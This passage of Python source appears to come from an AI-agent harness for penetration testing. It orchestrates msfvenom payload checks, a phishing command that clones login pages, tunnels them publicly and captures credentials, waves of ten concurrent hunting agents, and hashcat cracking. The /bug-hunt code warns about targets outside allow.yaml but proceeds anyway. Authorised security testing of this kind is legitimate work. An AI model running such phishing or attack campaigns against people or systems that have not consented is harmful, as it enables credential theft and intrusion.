                t.append(f"  {ext:<8}", style=f"bold {p.primary}")
                t.append(f"{spec.label:<26}", style=p.primary)
                t.append(spec.runs_on + "\n", style=p.dim)

        tool = payload_mod.probe_msfvenom()
        t.append("\n  MSFVENOM   ", style=f"bold {p.accent}")
        if tool.present:
            t.append(f"{tool.path}", style=p.primary)
            if tool.version:
                t.append(f"  ({tool.version})", style=p.dim)
            t.append("\n", style=p.dim)
        else:
            t.append("not installed — /payload cannot build anything\n",
                     style=p.amber)
            t.append("  ", style=p.dim)
            t.append("apt install metasploit-framework", style=p.primary)
            t.append("\n", style=p.dim)

        t.append("\n  Every pairing here was measured against a real msfvenom.\n",
                 style=p.dim)
        t.append("  Point it at targets you own or are authorised to test.\n",
                 style=p.amber)
        self._chat_pane().write_block(t)

    def _phish_usage(self) -> None:
        p = self.palette
        t = Text()
        t.append("  PHISH\n\n", style=f"bold {p.accent}")
        t.append("  /phish <host>     ", style=f"bold {p.primary}")
        t.append("clone the login page, serve it, tunnel it\n", style=p.dim)
        t.append("  /phish status     ", style=f"bold {p.primary}")
        t.append("show the live URLs and capture counts\n", style=p.dim)
        t.append("  /phish stop       ", style=f"bold {p.primary}")
        t.append("tear the campaign down\n", style=p.dim)
        t.append("\n  hits and credentials stream into ", style=p.dim)
        t.append("zim-pane", style=p.primary)
        t.append(" on the right.\n", style=p.dim)
        t.append("  campaigns land in ", style=p.dim)
        t.append(f"{Path(self.cfg.state_dir) / 'phish'}/<host>-<stamp>/\n",
                 style=p.primary)
        self._chat_pane().write_block(t)

    def _phish_status(self) -> None:
        camp = phish_mod.active()
        if camp is None or not camp.alive:
            self._sys_line("no phishing campaign is running", warn=True)
            return
        p = self.palette
        t = Text()
        t.append("  ◈ PHISH     ", style=f"bold {p.accent}")
        t.append(f"{camp.host}  ({'LIVE' if camp.alive else 'stopped'})\n",
                 style=p.primary)
        t.append("  ◈ LOCAL     ", style=f"bold {p.accent}")
        t.append(camp.local_url + "\n", style=p.primary)
        t.append("  ◈ PUBLIC    ", style=f"bold {p.accent}")
        t.append((camp.public_url or "none — LAN only") + "\n",
                 style=p.primary if camp.public_url else p.amber)
        t.append("  ◈ CLONE     ", style=f"bold {p.accent}")
        t.append(camp.clone_note + "\n", style=p.dim)
        t.append("  ◈ CAPTURED  ", style=f"bold {p.accent}")
        t.append(f"{len(camp.creds)} cred  ·  {len(camp.hits)} hit\n",
                 style=p.primary)
        self._chat_pane().write_block(t)

    def _phish_stop(self) -> None:
        camp = phish_mod.stop()
        pane = self._zim_pane()
        if pane is not None:
            pane.note({"kind": "stopped"})
        if camp is None:
            self._sys_line("no phishing campaign is running", warn=True)
            return
        self._sys_line(
            f"phish stopped — {camp.host}  ·  {len(camp.creds)} cred  ·  "
            f"{len(camp.hits)} hit  ·  {camp.directory}",
            ok=True,
        )

    @session_work(exclusive=True)
    async def _launch_phish(self, target: str) -> None:
        """Build the campaign off the UI thread: fetch + bind + tunnel."""
        self.busy = True
        bar = self._status_bar()
        bar.set_activity("phish: cloning", busy=True)
        try:
            camp = await asyncio.to_thread(
                phish_mod.start,
                self.cfg,
                target,
                self._on_phish_event,
                tunnel=True,
            )
        except Exception as e:  # noqa: BLE001
            self.busy = False
            bar.set_activity("idle", busy=False)
            bar.render_bar()
            self._sys_line(f"phish failed: {type(e).__name__}: {e}", warn=True)
            pane = self._zim_pane()
            if pane is not None:
                pane.hide()
            self.query_one("#input", Input).focus()
            return

        self.busy = False
        bar.set_activity("idle", busy=False)
        bar.render_bar()

        p = self.palette
        t = Text()
        t.append("  ◈ LOCAL     ", style=f"bold {p.accent}")
        t.append(camp.local_url + "\n", style=p.primary)
        t.append("  ◈ PUBLIC    ", style=f"bold {p.accent}")
        if camp.public_url:
            t.append(camp.public_url, style=f"bold {p.accent}")
            if camp.tunnel.tool:
                t.append(f"  via {camp.tunnel.tool}", style=p.dim)
            t.append("\n")
        else:
            t.append("none — LAN only", style=p.amber)
            if camp.tunnel.error:
                t.append(f"  ({camp.tunnel.error})", style=p.dim)
            t.append("\n")
        t.append("  ◈ CLONE     ", style=f"bold {p.accent}")
        t.append(camp.clone_note + "\n", style=p.dim)
        t.append("  ◈ LOGS      ", style=f"bold {p.accent}")
        t.append(str(camp.directory) + "\n", style=p.dim)
        t.append("  · watch zim-pane for hits and credentials\n", style=p.dim)
        self._chat_pane().write_block(t)
        self.query_one("#input", Input).focus()

    def _on_phish_event(self, event: dict) -> None:
        """Called from the HTTP thread. Queue only — never touch widgets."""
        with self._phish_q_lock:
            self._phish_events.append(event)

    def _drain_phish(self) -> None:
        with self._phish_q_lock:
            batch = list(self._phish_events)
            self._phish_events.clear()
        if not batch:
            return
        pane = self._zim_pane()
        if pane is None:
            return
        for ev in batch:
            pane.note(ev)
            if ev.get("kind") == "cred":
                user = ev.get("user") or "?"
                self._sys_line(f"phish cred  {user}  ·  {self._mask(ev.get('password') or '')}")

    @staticmethod
    def _mask(secret: str) -> str:
        if not secret:
            return "(empty)"
        if len(secret) <= 2:
            return "•" * len(secret)
        return secret[0] + "•" * (len(secret) - 2) + secret[-1]

    def _zim_pane(self) -> ZimPane | None:
        try:
            return self.query_one(ZimPane)
        except Exception:
            return None

    # ---- /bug-hunt --------------------------------------------------------
    def _cmd_scope_validator(self, args) -> None:
        """/scope-validator — paste a programme overview; write the scope files,
        recon the in-scope hosts read-only, and rank them as a tree.

        Opens a multi-line box so the whole overview arrives intact. Runs as a
        worker, because it makes model calls and network requests.
        """
        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        def _got(text: str | None) -> None:
            if not text:
                self._sys_line("scope-validator cancelled", warn=True)
                return
            self._run_scope_validator(text)

        self.push_screen(ScopePasteScreen(self.palette), _got)

    @session_work(exclusive=True)
    async def _run_scope_validator(self, overview: str) -> None:
        from .. import scope_validator as sv
        p = self.palette
        chat = self._chat_pane()
        bar = self._status_bar()

        self.busy = True
        self._cancelled = False
        self._set_rain(False)
        self._sys_line("scope-validator: reading the overview…")
        try:
            # 1. extract the structured scope from the pasted text
            bar.set_activity("scope: reading", busy=True)
            extracted = sv.parse_extraction(await self._collect_plain(
                sv.EXTRACT_PROMPT.format(overview=overview)))
            if extracted is None or not (extracted.in_scope or extracted.out_of_scope):
                self._sys_line(
                    "scope-validator: could not find any scope entries in that text — "
                    "nothing was written", warn=True)
                return
            if self._cancelled:
                return

            # 2. write and verify the scope files in the working directory
            allow, deny, skipped = sv.build_scope(extracted.in_scope, extracted.out_of_scope)
            dest = Path(self.cfg.workdir)
            allow_path, deny_path = sv.write_scope_files(
                dest, allow, deny, programme=extracted.programme)
            problems = sv.verify_scope_files(allow_path, deny_path)

            # 3. read-only recon of the in-scope hosts, deny-list respected
            hosts = [sv._host_of(e.asset) for e in extracted.in_scope]
            hosts = [h for h in dict.fromkeys(hosts) if h]
            self._sys_line(f"recon: {len(hosts)} in-scope host(s), read-only")
            bar.set_activity("scope: recon", busy=True)
            recon = await asyncio.to_thread(
                sv.recon_all, hosts, self.agent.scope)

            # 4. rank with the model, from the evidence
            bar.set_activity("scope: ranking", busy=True)
            in_assets = [e.asset for e in extracted.in_scope]
            ranked_raw = sv.parse_ranking(await self._collect_plain(
                sv.rank_prompt(extracted.programme, in_assets, recon)), in_assets)
            ranked, summary = ranked_raw if ranked_raw else (
                [sv.Ranked(a, i + 1, "unranked", "ranking unavailable") for i, a in enumerate(in_assets)],
                "")

            # 5. show the tree
            t = Text()
            t.append(f"  SCOPE VALIDATOR — {extracted.programme or 'programme'}\n\n",
                     style=f"bold {p.accent}")
            t.append(f"  wrote  {allow_path}\n", style=p.primary)
            t.append(f"  wrote  {deny_path}\n", style=p.primary)
            if skipped:
                t.append(f"  skipped {len(skipped)} asset(s) the guard cannot hold: "
                         f"{', '.join(skipped[:6])}\n", style=p.amber)
            for prob in problems:
                t.append(f"  ⚠ {prob}\n", style=p.amber)
            if extracted.rules:
                t.append("\n  RULES\n", style=f"bold {p.accent}")
                for rule in extracted.rules[:12]:
                    t.append(f"    · {rule}\n", style=p.dim)
            t.append("\n  TARGET ORDER\n", style=f"bold {p.accent}")
            if summary:
                t.append(f"  {summary}\n", style=p.primary)
            for r in ranked:
                host = sv._host_of(r.asset)
                t.append(f"    #{r.rank} ", style=f"bold {p.accent}")
                t.append(f"[{r.value}] ", style=p.dim)
                t.append(f"{r.asset}\n", style=p.primary)
                if host in recon:
                    t.append(f"        {sv.recon_line(recon[host])}\n", style=p.dim)
                if r.why:
                    t.append(f"        why: {r.why}\n", style=p.dim)
            if extracted.out_of_scope:
                t.append(f"\n  OUT OF SCOPE ({len(extracted.out_of_scope)})\n",
                         style=f"bold {p.accent}")
                for e in extracted.out_of_scope[:20]:
                    t.append(f"    ✕ {e.asset}", style=p.primary)
                    if e.note:
                        t.append(f" — {e.note}", style=p.dim)
                    t.append("\n")
            t.append("\n  The scope files are a declaration of what you are cleared "
                     "to test. Check them before you run a tool.\n", style=p.dim)
            chat.write_block(t)

            # The guard is re-read so the new files take effect this session.
            self.agent.scope = Scope.load(allow_path, deny_path)
            self._sync_rails()
        except Exception as e:  # noqa: BLE001 - surface, never leave the UI busy
            self._sys_line(f"scope-validator failed: {type(e).__name__}: {e}", warn=True)
        finally:
            self.busy = False
            bar.set_activity("", busy=False)

    async def _collect_plain(self, prompt: str) -> str:
        """One model turn with no tools, returning only its text."""
        parts: list[str] = []
        planner = self._team_agent_factory(
            dataclasses.replace(self.cfg, mode="plan"))
        async for ev in planner.run_turn(prompt):
            if ev.get("type") == "text_delta":
                parts.append(ev.get("text", ""))
        return "".join(parts)

    def _cmd_bug_hunt(self, args) -> None:
        """/bug-hunt [--fresh] [--wave N] [--loop] <target> — recon, then wave(s).

        Recon maps the target (or reuses notes already on disk), a read-only
        planner writes ten briefs, all ten run at once, their findings land in
        the wave's own directory — and by default the command stops there.
        Whether there is another wave is the operator's call, which is the
        point: a campaign that planned wave 2 straight after wave 1 found a
        critical was spending tokens on work nobody asked for and could not
        decline. ``--loop`` is the explicit opt-in to the other shape: keep
        planning and running waves until ``/stop-hunt`` sets the stop flag. See
        zimzilla/hunt.py.

        ``--wave N`` runs wave N specifically; without it the next wave the
        scope has not run yet. ``--fresh`` forces the mapping phase even when
        recon is on disk, for a target that has changed since the notes were
        written.
        """
        # The flags may sit either side of the target, because both read
        # naturally and an operator who has to remember which is which will get
        # it wrong. Stripped before the target is joined, so a stray flag never
        # reaches scope_slug and becomes part of a directory name.
        fresh = any(a in ("--fresh", "-f") for a in args)
        loop = any(a == "--loop" for a in args)
        rest = [a for a in args if a not in ("--fresh", "-f", "--loop")]

        # --wave takes a value, so it is parsed rather than filtered: the flag
        # and the number after it are both consumed, and every malformed form
        # is refused here rather than becoming part of the target string.
        wave_number: int | None = None
        stripped: list[str] = []
        i = 0
        while i < len(rest):
            arg = rest[i]
            if arg == "--wave" or arg.startswith("--wave="):
                value = arg.partition("=")[2] if "=" in arg else (
                    rest[i + 1] if i + 1 < len(rest) else "")
                if "=" not in arg:
                    i += 1  # consume the value too
                if not value:
                    self._sys_line(
                        "--wave needs a number, e.g. /bug-hunt x.com --wave 2",
                        warn=True)
                    return
                if not value.isdigit() or int(value) < 1:
                    self._sys_line(
                        f"⚠ --wave takes a wave number of 1 or more, not "
                        f"{value!r}. Wave 0 is recon — it has no briefs to "
                        "run.", warn=True)
                    return
                wave_number = int(value)
            else:
                stripped.append(arg)
            i += 1
        rest = stripped

        if not rest:
            self._hunt_usage()
            return

        target = " ".join(rest).strip()

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        # Warn but proceed. AGENTS.md treats any target the operator declares as
        # authorised, so an unarmed session is a notice, not a refusal — but the
        # out-of-scope guard still hard-blocks mid-hunt, and an operator who
        # does not know the session is unarmed would read that as a failure.
        allowed, reason = self.agent.scope.allows(target)
        p = self.palette
        if not allowed:
            self._sys_line(f"⚠ not in allow.yaml — {reason}", warn=True)
            self._sys_line("hunting anyway; out-of-scope hosts stay hard-blocked")

        # The scope decides the directory, and a target that is not host-shaped
        # is refused here rather than slugged into a misleading folder name.
        # This used to accept anything: a sentence typed into the target field
        # became a directory named after its first sixty characters.
        try:
            directory = hunt_mod.case_dir(self.cfg, target)
        except ValueError as e:
            self._sys_line(f"⚠ {e}", warn=True)
            return

        # What recon the campaign will actually run. Probed here rather than
        # only reported once the campaign starts, because "we already have this
        # mapped" is the fact that decides whether the operator waits minutes or
        # gets briefs immediately — and they should know before, not after.
        reused = None if fresh else hunt_mod.find_recon(directory)

        t = Text()
        t.append("  ◈ HUNT      ", style=f"bold {p.accent}")
        t.append(f"{target}\n", style=f"bold {p.primary}")
        t.append("  ◈ RECON     ", style=f"bold {p.accent}")
        if fresh:
            t.append("--fresh — remapping the target\n", style=p.primary)
        elif reused is not None:
            t.append(
                f"reusing notes from {reused.path.name} "
                f"({reused.age_days}d old) — no remap\n",
                style=p.primary,
            )
        else:
            t.append("mapping the surface\n", style=p.primary)
        # The wave that will actually run. Without --wave it is the next one the
        # scope has not run, which for a repeat hunt is not 1 — and an operator
        # who cannot see the number cannot tell whether they are continuing a
        # campaign or overwriting it.
        running = wave_number or hunt_mod.next_wave_number(directory)
        t.append("  ◈ WAVE      ", style=f"bold {p.accent}")
        t.append(f"wave {running} — ", style=f"bold {p.primary}")
        if loop:
            wave_tail = (
                f"{hunt_mod.HUNT_WAVE_SIZE} agents, all concurrent — looping "
                f"until /stop-hunt\n"
            )
        elif wave_number is None:
            wave_tail = (
                f"{hunt_mod.HUNT_WAVE_SIZE} agents, all concurrent, then it "
                f"stops\n"
            )
        else:
            wave_tail = f"{hunt_mod.HUNT_WAVE_SIZE} agents, all concurrent\n"
        t.append(wave_tail, style=p.primary)
        t.append("  ◈ EVIDENCE  ", style=f"bold {p.accent}")
        t.append(str(directory) + "\n", style=p.dim)
        t.append("  ◈ NOTICE    ", style=f"bold {p.amber}")
        t.append(
            "authorised use only — your own asset, a consented audit, "
            "or a declared engagement\n",
            style=p.dim,
        )
        t.append("  · ", style=p.dim)
        t.append("/stop-hunt", style=p.primary)
        t.append(
            " ends the hunt   ·   " if loop else " ends the wave   ·   ",
            style=p.dim,
        )
        t.append("/summary-hunt", style=p.primary)
        t.append(" writes the report   ·   ", style=p.dim)
        t.append("/report-bug-hunt", style=p.primary)
        t.append(" evidence only   ·   ", style=p.dim)
        t.append("/findings", style=p.primary)
        t.append(" shows the tracker\n", style=p.dim)
        self._chat_pane().write_block(t)

        pane = self._zim_pane()
        if pane is not None:
            pane.show_hunt(target, hunt_mod.HUNT_WAVE_SIZE)

        self._run_hunt(target, fresh=fresh, wave_number=wave_number, loop=loop)

    def _hunt_usage(self) -> None:
        p = self.palette
        t = Text()
        t.append("  BUG HUNT\n\n", style=f"bold {p.accent}")
        t.append("  /bug-hunt <target>   ", style=f"bold {p.primary}")
        t.append("recon, then the next wave of 10 agents, then stop\n", style=p.dim)
        t.append("  /bug-hunt <target> --wave N  ", style=f"bold {p.primary}")
        t.append("run wave N specifically (wave 1 first)\n", style=p.dim)
        t.append("  /bug-hunt --fresh <target>  ", style=f"bold {p.primary}")
        t.append("remap even if recon is already on disk\n", style=p.dim)
        t.append("  /bug-hunt <target> --loop    ", style=f"bold {p.primary}")
        t.append("wave after wave until /stop-hunt\n", style=p.dim)
        t.append("  /stop-hunt           ", style=f"bold {p.primary}")
        t.append("end the wave and print what it found\n", style=p.dim)
        t.append("  /summary-hunt        ", style=f"bold {p.primary}")
        t.append("the report — what each wave did (works mid-wave)\n", style=p.dim)
        t.append("  /report-bug-hunt     ", style=f"bold {p.primary}")
        t.append("evidence only, every wave, no narrative\n", style=p.dim)
        t.append("  /findings            ", style=f"bold {p.primary}")
        t.append("the tracker — every bug found, worst first\n", style=p.dim)
        t.append("\n  Each wave: the planner reads what every earlier wave found and\n",
                 style=p.dim)
        t.append("  aims the next ten somewhere new. Run it under ", style=p.dim)
        t.append("/mode zim", style=p.primary)
        t.append(" so the\n  agents follow your AGENTS.md doctrine.\n", style=p.dim)
        t.append("\n  evidence lands in ", style=p.dim)
        t.append(f"{Path(self.cfg.state_dir) / 'hunts'}/<scope>/\n",
                 style=p.primary)
        t.append("  one directory per scope, reused, and one directory per wave:\n",
                 style=p.dim)
        t.append("  wave-N/plan.md and wave-N/findings/ sit together, so the tree\n",
                 style=p.dim)
        t.append("  says what each wave aimed at and what it found\n", style=p.dim)
        self._chat_pane().write_block(t)

    # ---- /clip -------------------------------------------------------------
    def _cmd_clip(self, args) -> None:
        """/clip <url> [count] — find the best moments and cut them.

        A router with a worker, like `/see`: the download and the two analysis
        passes are minutes of subprocess work, so they run off the UI thread and
        the result comes back as one normal turn. The ranking is computed here
        rather than by the model — see ``clip.py`` for why — and the model is
        asked for the part a signal cannot do: naming what each moment is.
        """
        opts, err = clip_mod.parse_args(args)
        if err:
            self._sys_line(err, warn=True)
            self._sys_line(clip_mod.usage_lines()[0])
            return
        if opts.help:
            for line in clip_mod.usage_lines():
                self._sys_line(line)
            return

        missing = clip_mod.missing_tools()
        if missing:
            self._sys_line(
                f"/clip needs {' and '.join(missing)} — install "
                f"{'them' if len(missing) > 1 else 'it'} and run it again",
                warn=True)
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        # The scope guard applies here as it does to every other network tool:
        # a URL is a host, and a host that is out of scope is not fetched.
        from urllib.parse import urlsplit
        try:
            clean = browser_mod.normalise_url(opts.url)
        except browser_mod.BrowserError as e:
            self._sys_line(str(e), warn=True)
            return
        host = urlsplit(clean).hostname or ""
        allowed, reason = self.agent.scope.allows(host)
        if not allowed:
            self._sys_line(f"⛔ BLOCKED — SCOPE GUARD — {host}: {reason}", warn=True)
            return
        opts.url = clean

        self.busy = True
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity("reading the video", busy=True)
        self._sys_line(f"clip: reading {clean}")
        self._clip_worker(opts)

    @session_work(exclusive=True, thread=True, group="clip")
    def _clip_worker(self, opts) -> None:
        """The blocking half: probe, download, analyse, rank, cut.

        Every step reports through ``_clip_note`` so the transcript shows what
        is happening — a two-hour source is a minute of work before the first
        clip exists, and a silent minute reads as a hang.
        """
        try:
            self._clip_run(opts)
        except clip_mod.ClipError as e:
            self.call_from_thread(self._clip_failed, str(e))
        except Exception as e:  # noqa: BLE001 - a worker must not kill the app
            self.call_from_thread(
                self._clip_failed, f"{type(e).__name__}: {e}")

    def _clip_note(self, message: str) -> None:
        """A progress line from the worker, on the UI thread."""
        self.call_from_thread(self._sys_line, message)

    def _clip_run(self, opts) -> None:
        """The worker body. Runs on a thread; touches no widget directly."""
        video, err = clip_mod.probe(opts.url)
        if video is None:
            self.call_from_thread(self._clip_failed, err)
            return

        if video.is_live and not opts.live:
            self.call_from_thread(
                self._clip_failed,
                "that stream is live — there is no end to rank against. "
                "Use /clip <url> --live to capture a bounded window from the "
                "live edge, or wait for the VOD.")
            return

        case = clip_mod.case_dir(self.cfg, video)
        work = case / "work"
        work.mkdir(parents=True, exist_ok=True)

        self._clip_note(
            f"  {video.title or video.url}\n"
            f"  {video.channel or 'unknown channel'} · "
            f"{clip_mod.human_time(video.duration) if video.duration else 'live'}")

        # A live window is captured as a section; an ordinary video is
        # downloaded once and cut locally, which is what makes N clips cost one
        # download rather than N.
        if video.is_live and opts.live:
            start, end, note = clip_mod.plan_live(video)
            if note:
                self._clip_note(f"  {note}")
            self._clip_note("  capturing the window…")
            source, err = clip_mod.download_section(
                opts.url, work, start, end, height=opts.height)
            if source is None:
                self.call_from_thread(self._clip_failed, err)
                return
            audio_path = source
            video_path = source
        elif opts.dry_run:
            # A dry run only ranks, so it only needs the audio: ~30 MB for two
            # hours against ~1.5 GB for the video. Paying for the video to
            # print a shortlist would make the cheap mode the expensive one.
            self._clip_note("  downloading the audio track…")
            audio_path, err = clip_mod.download_audio(opts.url, work)
            if audio_path is None:
                self.call_from_thread(self._clip_failed, err)
                return
            video_path = None
        else:
            # One download, at the delivery height, serving three jobs: the
            # audio ranking, the visual pass, and the cut itself. The audio
            # track is inside it, so a separate audio download would be a
            # second transfer of data already on disk.
            self._clip_note(f"  downloading the video at {opts.height}p…")
            video_path, verr = clip_mod.download_video(
                opts.url, work, height=opts.height)
            if video_path is None:
                self.call_from_thread(
                    self._clip_failed,
                    f"could not download the video to cut from: {verr}")
                return
            audio_path = video_path

        self._clip_note("  measuring audio energy…")
        audio = clip_mod.audio_energy(audio_path)
        visual = None
        if video_path is not None:
            self._clip_note("  measuring visual change…")
            try:
                visual = clip_mod.visual_change(video_path)
            except clip_mod.ClipError as e:
                self._clip_note(f"  visual pass failed ({e}) — ranking on audio")

        # Two tiers: how many to *cut* scales with the source, how many to
        # *show* is the operator's count or the default ten. `plan_count`
        # resolves the first; `opts.show` is the second.
        #
        # The length to scale against is the *rankable* length, not the
        # video's: a live stream reports duration 0 and is ranked inside the
        # captured window, so scaling against 0 would ask for the floor of 3
        # clips from half an hour of material.
        rankable = video.duration
        if video.is_live and opts.live:
            _s, _e, _n = clip_mod.plan_live(video)
            rankable = max(0.0, _e - _s)
        if opts.start is not None or opts.end is not None:
            lo = opts.start or 0.0
            hi = opts.end if opts.end is not None else rankable
            rankable = max(0.0, hi - lo)
        cut_count = clip_mod.plan_count(
            rankable, asked=opts.count, length=opts.length)
        self._clip_note(
            f"  cutting {cut_count} clips from "
            f"{clip_mod.human_time(rankable) if rankable else 'the source'}"
            f" · showing the top {min(opts.show, cut_count)}")

        moments = clip_mod.rank(
            audio, visual, count=cut_count, length=opts.length,
            min_gap=opts.min_gap, start=opts.start, end=opts.end)
        if not moments:
            self.call_from_thread(
                self._clip_failed,
                "no moments were found — the range may be too short, or the "
                "audio may be silent throughout")
            return

        # Captions and chat are context for the model, never a ranking signal.
        # Both are best-effort: a 429 on the subtitle endpoint is the normal
        # case, not a failure.
        cues: list = []
        cap_path, _ = clip_mod.fetch_captions(opts.url, work)
        if cap_path is not None:
            try:
                cues = clip_mod.parse_vtt(cap_path.read_text(errors="replace"))
            except OSError:
                cues = []
        chat_path, _ = clip_mod.fetch_chat(opts.url, work)
        for moment in moments:
            if cues:
                moment.transcript = clip_mod.transcript_between(
                    cues, moment.start, moment.end)
            if chat_path is not None:
                moment.title = clip_mod.chat_between(
                    chat_path, moment.start, moment.end)

        if opts.dry_run:
            self.call_from_thread(
                self._clip_done, video, moments, [], case, True, opts.show)
            return

        outdir = Path(opts.out).expanduser() if opts.out else (case / "clips")
        self._clip_note(f"  cutting {len(moments)} clips…")
        made, errors = clip_mod.cut_all(
            video_path, moments, outdir, height=opts.height,
            quality=opts.quality)
        for line in errors:
            self._clip_note(f"  {line}")
        self.call_from_thread(
            self._clip_done, video, moments, made, case, False, opts.show)

    def _clip_failed(self, message: str) -> None:
        """The worker failed: say why, and hand the prompt back."""
        self.busy = False
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity("idle", busy=False)
        self._sys_line(f"/clip failed: {message}", warn=True)
        self.query_one("#input", Input).focus()

    def _clip_done(self, video, moments, made, case: Path, dry_run: bool,
                   show: int = clip_mod.DEFAULT_CLIPS) -> None:
        """The UI half: show the shortlist, then ask the model to name them.

        *moments* is everything that was cut; *show* is how many of them the
        operator asked to see. The rest are on disk and listed in moments.json,
        which is the point of cutting more than is shown: the shortlist is the
        ten worth reading, and the hundred are there if one of them is wanted.
        """
        p = self.palette
        chat = self._chat_pane()
        self.busy = False
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity("idle", busy=False)

        t = Text()
        t.append("  ◈ CLIP      ", style=f"bold {p.accent}")
        t.append((video.title or video.url)[:100] + "\n", style=p.primary)
        t.append("  ◈ SOURCE    ", style=f"bold {p.accent}")
        t.append(f"{video.channel or 'unknown'} · "
                 f"{clip_mod.human_time(video.duration)}\n", style=p.dim)
        t.append("  ◈ CASE      ", style=f"bold {p.accent}")
        t.append(str(case) + "\n", style=p.dim)
        t.append("  ◈ RANKED    ", style=f"bold {p.accent}")
        t.append(f"{len(moments)} moment(s) by audio energy, audio change and "
                 f"visual change\n", style=p.dim)
        if len(moments) > show:
            t.append("  ◈ SHOWING   ", style=f"bold {p.accent}")
            t.append(f"the top {show} of {len(moments)} — the rest are on disk "
                     f"and in moments.json\n", style=p.dim)
        if dry_run:
            t.append("  ◈ DRY RUN   ", style=f"bold {p.amber}")
            t.append("nothing was cut\n", style=p.dim)
        chat.write_block(t)

        # The shortlist is the top *show*; everything cut is still written to
        # moments.json and left in clips/, so nothing is lost by showing ten.
        shortlist = moments[:show]
        for line in clip_mod.summary_lines(video, shortlist, made):
            self._sys_line(line)

        if dry_run:
            self.query_one("#input", Input).focus()
            return

        # The ranking is written as data as well as shown as prose, so a later
        # run, a script or the model can read the numbers without parsing the
        # transcript.
        try:
            clip_mod.write_moments(case, video, moments, made)
        except OSError as e:
            self._sys_line(f"could not write moments.json: {e}", warn=True)

        prompt = clip_mod.build_prompt(video, case, shortlist,
                                       count=len(shortlist),
                                       cut=len(moments))
        label = video.title or video.url
        if len(label) > 60:
            label = label[:59] + "…"
        self._run_turn(
            prompt,
            display=f"⚑ /clip {label}",
            finalise=lambda: self._finalise_clip(case),
            deliverable=Deliverable(path=case / "report.md", label="report.md"),
        )

    def _finalise_clip(self, case: Path) -> None:
        """Archive the run's report, and keep the case directory.

        Deliberately not osint's policy: osint deletes its case because the
        clones and API dumps have no further use, but a clip case holds the
        clips, and a report that outlived the files it describes would be a
        catalogue of things that no longer exist. So the report is copied out
        to ``<state_dir>/reports/`` and the case stays.
        """
        report = clip_mod.finalise_case(self.cfg, case)
        if report is not None:
            self._sys_line(f"report archived: {report}", ok=True)
            self._sys_line(f"clips kept: {case / 'clips'}")
        else:
            self._sys_line(
                f"no report found — clips kept for inspection: {case / 'clips'}",
                warn=True)

    # ---- /crack ------------------------------------------------------------
    def _cmd_crack(self, args) -> None:
        """/crack <file|dir> [--mode N] [--max-time S] [--deep] — crack hashes offline.

        A router, like `/osint`: identify what is in the file, work out what is
        affordable on *this* host, print that arithmetic, then hand the playbook
        to the main agent as one turn. The estimate is the feature — there is no
        GPU here, and an operator who starts a rule set against a Kerberoast hash
        without knowing it is a ten-minute run will cancel it.
        """
        p = self.palette

        path_arg, mode, max_time, deep, err = _parse_crack_args(args)
        if err:
            self._sys_line(err, warn=True)
            return
        if not path_arg:
            self._sys_line(
                "usage: /crack <file|dir> [--mode N] [--max-time S] [--deep]",
                warn=True)
            return

        source, verr = crack_mod.validate_path(path_arg)
        if source is None:
            self._sys_line(verr, warn=True)
            return

        if shutil.which("hashcat") is None:
            self._sys_line(
                "hashcat is not installed — /crack drives hashcat. Install it "
                "(apt install hashcat) and try again.", warn=True)
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        detected = crack_mod.identify(source)
        # A `--mode` the operator gave wins; otherwise the most prevalent format
        # found. A file that identifies as nothing still runs — the playbook
        # tells the agent to establish the mode with `--identify` — but the
        # banner has to say the estimate is unknown rather than invent one.
        chosen = mode if mode is not None else (detected[0].mode if detected else None)

        case = crack_mod.case_dir(self.cfg, source)
        pot = crack_mod.potfile(self.cfg)

        t = Text()
        t.append("  ⚒ TARGET    ", style=f"bold {p.accent}")
        t.append(f"{source}\n", style=p.primary)
        t.append("  ⚒ EVIDENCE  ", style=f"bold {p.accent}")
        t.append(str(case) + "\n", style=p.dim)
        t.append("  ⚒ POTFILE   ", style=f"bold {p.accent}")
        t.append(f"{pot}  (shared across runs)\n", style=p.dim)

        if detected:
            t.append("  ⚒ FORMATS   ", style=f"bold {p.accent}")
            t.append(", ".join(
                f"{d.name} ×{d.count}" for d in detected) + "\n", style=p.primary)
        else:
            t.append("  ⚒ FORMATS   ", style=f"bold {p.accent}")
            t.append("none recognised — the agent will run `hashcat --identify`\n",
                     style=p.amber)

        if chosen is not None:
            rate = crack_mod.rate_for(chosen)
            t.append("  ⚒ RATE      ", style=f"bold {p.accent}")
            t.append(
                f"{crack_mod.HASH_MODES.get(chosen, (f'mode {chosen}',))[0]} · "
                f"{rate / 1e6:,.1f} MH/s  ", style=p.primary)
            t.append("(CPU only — this host has no GPU)\n", style=p.dim)

            plan = crack_mod.plan(chosen, max_time, deep=deep)
            t.append("  ⚒ PLAN      ", style=f"bold {p.accent}")
            t.append(f"budget {crack_mod.human_time(max_time)}\n", style=p.primary)
            for ps in plan:
                mark = "run " if ps.run else "skip"
                style = p.primary if ps.run else p.dim
                t.append(f"      [{mark}] ", style=style)
                t.append(f"{ps.stage.name:<38}", style=style)
                t.append(f"~{crack_mod.human_time(ps.seconds):>7}", style=style)
                if not ps.run:
                    t.append(f"   {ps.reason}", style=p.dim)
                t.append("\n")
        else:
            t.append("  ⚒ PLAN      ", style=f"bold {p.accent}")
            t.append("cannot estimate until the mode is known\n", style=p.amber)

        t.append("  ⚒ NOTICE    ", style=f"bold {p.amber}")
        t.append(
            "authorised use only — hashes you are entitled to test\n", style=p.dim)
        self._chat_pane().write_block(t)

        prompt = crack_mod.build_prompt(self.cfg, source, case, detected, max_time)
        label = f"⚒ /crack {source.name}" if source.is_file() else f"⚒ /crack {source}"
        self._run_turn(
            prompt,
            display=label,
            finalise=lambda: self._finalise_crack(case),
            # Same shape as /osint: the run exists to produce report.md, so it
            # gets the same nudge-then-report-honestly treatment.
            deliverable=Deliverable(path=case / "report.md", label="report.md"),
        )

    def _finalise_crack(self, case: Path) -> None:
        """Archive the run's report, and keep the case directory.

        Deliberately not osint's policy: osint deletes its case because the
        clones and API dumps have no further use, but a crack case holds the hash
        copy and the potfile, and the potfile is what makes a *second* run pick
        up where this one stopped. So the report is copied out to
        ``<state_dir>/reports/`` and the case stays.
        """
        report = crack_mod.finalise_case(self.cfg, case)
